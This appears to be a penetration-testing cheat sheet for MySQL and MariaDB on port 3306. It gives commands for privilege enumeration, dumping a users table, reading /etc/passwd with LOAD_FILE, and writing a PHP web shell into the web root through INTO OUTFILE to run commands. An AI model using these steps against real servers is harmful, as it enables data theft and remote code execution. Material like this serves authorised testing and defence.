---
title: "3306 - MySQL & MariaDB"
description: "Database enumeration, FILE privileges, server-side file reads and writes."
icon: database
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  tags:
    visible: false
---

# 3306 - MySQL & MariaDB

<p><i class="fa-database" style="color:orange;">:database:</i> <strong>3306/TCP</strong></p>

<details open>

<summary>Connect and inspect privileges</summary>

{% code title="Connect with a password prompt" overflow="wrap" %}
```bash
TARGET=192.0.2.10
PORT=3306
USER=analyst

mysql --protocol=TCP -h "$TARGET" -P "$PORT" -u "$USER" -p
```
{% endcode %}

{% code title="Inspect identity, grants and file restrictions" overflow="wrap" %}
```sql
SELECT VERSION(), USER(), CURRENT_USER();
SHOW GRANTS;
SHOW VARIABLES LIKE 'secure_file_priv';
SHOW DATABASES;
```
{% endcode %}

</details>

<details open>

<summary>Tables and data</summary>

{% code title="Inspect a discovered application table" overflow="wrap" %}
```sql
USE appdb;
SHOW TABLES;
DESCRIBE users;
SELECT * FROM users LIMIT 10;
```
{% endcode %}

</details>

<details open>

<summary>Server-side files</summary>

{% code title="Read a file" overflow="wrap" %}
```sql
SELECT LOAD_FILE('/etc/passwd');
```
{% endcode %}

{% code title="Write a marker into an allowed directory" overflow="wrap" %}
```sql
SELECT 'mysql-audit' INTO OUTFILE '/var/lib/mysql-files/mysql-audit.txt';
```
{% endcode %}

Needs FILE privilege, an allowed server path and OS access. secure_file_priv limits the directory; NULL disables file operations. Writes require a new filename. Remove the marker afterward.

</details>

<details open>

<summary>File write to PHP execution</summary>

{% code title="Write a PHP proof into a confirmed executable web path" overflow="wrap" %}
```sql
SELECT '<?php echo shell_exec("id"); ?>' INTO OUTFILE '/var/www/html/mysql-audit.php';
```
{% endcode %}

Requires an allowed writable web root and a PHP handler. Request the mapped URL, confirm the identity and delete the proof file.

</details>
